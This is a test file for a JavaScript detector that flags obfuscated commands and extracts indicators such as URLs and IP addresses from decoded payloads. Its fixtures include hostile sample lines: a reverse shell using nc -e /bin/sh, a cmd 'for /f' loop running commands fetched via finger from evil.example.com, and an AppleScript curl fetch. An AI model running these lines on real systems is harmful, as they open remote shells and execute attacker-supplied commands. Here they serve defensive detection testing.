'use strict';
// decoder-ioc-chokepoint.test.js — sentinel-gated _patternIocs emissions
// via DecoderIoc across obfuscation decoders.

const test = require('node:test');
const assert = require('node:assert/strict');
const { loadModules, host } = require('../helpers/load-bundle.js');

const detectorModules = [
  'src/constants.js',
  'src/decoder-ioc.js',
  'src/encoded-content-detector.js',
  'src/decoders/safelinks.js',
  'src/decoders/whitelist.js',
  'src/decoders/entropy.js',
  'src/decoders/ioc-extract.js',
  'src/decoders/base64-hex.js',
  'src/decoders/cmd-obfuscation.js',
];

test('DecoderIoc.pattern drops labels carrying unresolved sentinels', () => {
  const ctx = loadModules(['src/constants.js', 'src/decoder-ioc.js'], {
    expose: ['DecoderIoc', 'hasUnresolvedSentinel'],
  });
  const bad = ctx.DecoderIoc.pattern('sink — https://⟨unresolved:HOST⟩/path', 'high');
  assert.equal(bad, null);
  const good = ctx.DecoderIoc.pattern('AppleScript Reassembled Shell Command', 'high');
  assert.ok(good);
  assert.equal(good.severity, 'high');
});

test('applescript runtime URL fetch: _patternIocs omit sentinel-bearing URL labels', () => {
  const ctx = loadModules([
    ...detectorModules,
    'src/decoders/applescript-obfuscation.js',
  ]);
  const d = new ctx.EncodedContentDetector();
  const text = [
    'set _u to do shell script "curl -s https://⟨unresolved:HOST⟩/x"',
  ].join('\n');
  const cands = d._findCommandObfuscationCandidates(text, {}) || [];
  const hits = host(cands).filter(c => c.technique === 'AppleScript Runtime URL Fetch');
  for (const c of hits) {
    if (!Array.isArray(c._patternIocs)) continue;
    for (const row of c._patternIocs) {
      assert.ok(!ctx.hasUnresolvedSentinel(row.url),
        `sentinel leaked into _patternIocs: ${row.url}`);
    }
  }
});

test('cmd for /f do call: _patternIocs emitted via DecoderIoc', () => {
  const ctx = loadModules(detectorModules);
  const d = new ctx.EncodedContentDetector();
  const text = 'for /f "tokens=*" %A in (\'finger user@evil.example.com\') do call %A';
  const cands = d._findCommandObfuscationCandidates(text, {}) || [];
  const cand = host(cands).find(c => c._forFCall);
  assert.ok(cand, `expected for /f candidate; got ${JSON.stringify(host(cands))}`);
  assert.ok(Array.isArray(cand._patternIocs) && cand._patternIocs.length === 1);
  assert.match(cand._patternIocs[0].url, /for\s*\/f.*call %X/i);
  assert.equal(cand._patternIocs[0].severity, 'high');
});

test('DecoderIoc.pattern: rejects invalid severity', () => {
  const ctx = loadModules(['src/constants.js', 'src/decoder-ioc.js'], {
    expose: ['DecoderIoc'],
  });
  assert.throws(() => ctx.DecoderIoc.pattern('https://x.invalid/', 'hight'), RangeError);
  assert.throws(() => ctx.DecoderIoc.pattern('https://x.invalid/', 'HIGH'), RangeError);
  // Valid values pass:
  for (const sev of ['low', 'medium', 'high', 'critical']) {
    assert.equal(ctx.DecoderIoc.pattern('https://x.invalid/', sev).severity, sev);
  }
});
test('decoded payload indicators: a version is not an address', () => {
  const ctx = loadModules(detectorModules);
  const d = new ctx.EncodedContentDetector();
  const text = '[["Chromium","140.0.7339.127"],["Not=A?Brand","24.0.0.0"]] version="1.2.3.4" ModuleVersion=\'2.0.1.5\' beacon 203.0.113.9 and 45.33.2.17';
  const ips = host(d._extractIOCsFromDecoded(new TextEncoder().encode(text)).filter(i => i.type === 'IP Address').map(i => i.url)).sort();
  assert.deepEqual(ips, ['203.0.113.9', '45.33.2.17']);
  // A flag, or a word that only ends in "version", hides nothing; a `v` on
  // the number and an identifier ending in Version do.
  const t2 = "bash -c 'nc -v 45.33.32.156 4444 -e /bin/sh'\nconversion 198.51.100.7\nsubversion 198.51.100.8\n"
    + 'v1.2.3.4 server_version=5.6.7.8 FileVersion: "9.8.7.6" assemblyVersion=\'4.3.2.1\' VERSION 2.2.2.3\n';
  const ips2 = host(d._extractIOCsFromDecoded(new TextEncoder().encode(t2)).filter(i => i.type === 'IP Address').map(i => i.url)).sort();
  assert.deepEqual(ips2, ['198.51.100.7', '198.51.100.8', '45.33.32.156']);
});
